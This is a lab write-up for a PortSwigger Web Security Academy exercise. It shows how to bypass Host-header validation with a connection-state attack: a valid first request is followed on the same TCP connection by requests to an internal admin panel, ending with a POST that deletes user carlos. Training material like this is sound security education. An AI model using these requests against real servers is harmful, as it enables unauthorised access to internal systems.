---
title: "Bypassing Validation by Connection State | PortSwigger"
description: >-
  Bypassing Validation by Connection State notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Bypassing Validation by Connection State

### Host Validation Bypass via Connection State Attack

{% embed URL="https://portswigger.net/web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack" %}

**Description of vulnerability**

This lab has a **SSRF-type vulnerability based on routing via Host** header, linked to poor status management of the server-side connection.

Although the front server seems to properly validate the `Host` header, it makes a dangerous ** hypothesis**:

> All requests sent on the same TCP connection are considered reliable if the **first request** is valid.

This allows to inject a later malicious request on the same connection, bypassing the initial validation.

**Lab objective**

* Access the internal administration panel:/
`HTTP://192.168.0.1/admin`
* Delete user **carlos**

**Observation initiale**

A direct request to internal IP is blocked:

```http
GET / HTTP/1.1
Host: 192.168.0.1
```

The server rejects this request, which confirms that a `Host` validation is in place **at the first request**.

<figure><img src="../../.gitbook/assets/{66EAD875-C290-48AB-86B2-6054CF9ECE86}.png" alt=""><figcaption></figcaption></figure>

**Operation: connection state attack**

The idea is to send ** several requests on the same TCP connection**:

1. A legitimate first request to the public host (accepted).
2. A second malicious request to internal IP, sent **on the same connection**.

<figure><img src="../../.gitbook/assets/{7C1D0937-5E3E-4E83-8F29-42F59338EF12}.png" alt=""><figcaption></figcaption></figure>

In Burp Suite, this is done by:

* Grouping requests
* Using **Send group in single connection**

<figure><img src="../../.gitbook/assets/{E961F29C-9FAA-4C08-A8CE-75A3D270193E}.png" alt=""><figcaption></figcaption></figure>

**Access to the administration panel**

Once the connection is established with a valid query, the following request to the internal admin is accepted:

```http
GET /admin HTTP/1.1
Host: 192.168.0.1
```

The internal administration panel then becomes accessible.

<figure><img src="../../.gitbook/assets/{C76FC4FB-52F9-4BFD-B3F9-CE9040DB5411}.png" alt=""><figcaption></figcaption></figure>

**Deletion of the user**

Removing the user requires a POST query:

```http
POST /admin/delete HTTP/1.1
Host: 192.168.0.1

csrf=ppBVKn8wVrgZifEETHsn48Hykwiq8yFO&username=carlos
```

Server response:

<figure><img src="../../.gitbook/assets/{2A1D959A-10BF-4B0A-A3FF-6907C0A91CD6}.png" alt="" width="446"><figcaption></figcaption></figure>
